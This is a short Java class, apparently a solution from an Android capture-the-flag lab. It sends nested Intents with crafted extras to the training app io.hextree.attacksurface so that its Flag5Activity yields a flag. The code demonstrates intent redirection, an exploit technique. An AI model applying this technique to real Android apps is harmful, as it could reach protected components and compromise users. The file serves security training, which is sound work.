package com.example.appatack;

import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;

public class Flag5Activity {
    public static void getFlag5(Context context) {
                Intent intent3 = new Intent();
        intent3.putExtra("reason", "back");

        Intent intent2 = new Intent();
        intent2.putExtra("return", 42);
        intent2.putExtra("nextIntent", intent3);

        Intent firstIntent = new Intent();
        String packageName = "io.hextree.attacksurface";
        String activityName = "activities.Flag5Activity";
        firstIntent.putExtra("android.intent.extra.INTENT", intent2);
        firstIntent.setComponent(new ComponentName(packageName, packageName + "." + activityName));
        context.startActivity(firstIntent);
    }
}